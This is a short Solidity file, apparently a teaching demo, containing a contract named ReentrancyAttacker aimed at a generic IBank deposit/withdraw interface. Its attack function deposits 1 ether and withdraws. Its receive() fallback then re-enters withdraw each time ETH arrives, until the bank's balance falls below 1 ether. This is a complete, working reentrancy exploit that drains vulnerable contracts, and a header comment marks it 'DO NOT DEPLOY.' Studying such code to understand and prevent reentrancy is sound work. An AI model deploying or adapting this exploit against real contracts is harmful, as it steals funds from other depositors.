// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

// ATTACK DEMO. DO NOT DEPLOY.
contract ReentrancyAttacker {
    IBank public bank;

    constructor(IBank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "need 1 ether");
        bank.deposit{value: 1 ether}();
        bank.withdraw();
    }

    // runs every time the bank sends us ETH
    receive() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdraw();
        }
    }
}
